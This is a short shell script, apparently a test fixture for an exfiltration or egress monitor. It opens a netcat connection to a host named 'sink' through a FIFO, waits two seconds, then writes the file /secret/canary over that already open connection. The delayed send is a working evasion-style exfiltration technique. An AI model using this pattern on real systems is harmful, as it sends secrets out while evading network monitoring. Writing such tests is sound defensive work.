#!/bin/sh
# Соединение из «пула»: connect сейчас, данные через 2 с по уже открытому fd.
rm -f /tmp/f; mkfifo /tmp/f
nc sink 9000 <>/tmp/f &
NCPID=$!
sleep 2
cat /secret/canary > /tmp/f
sleep 1
kill $NCPID 2>/dev/null
exit 0
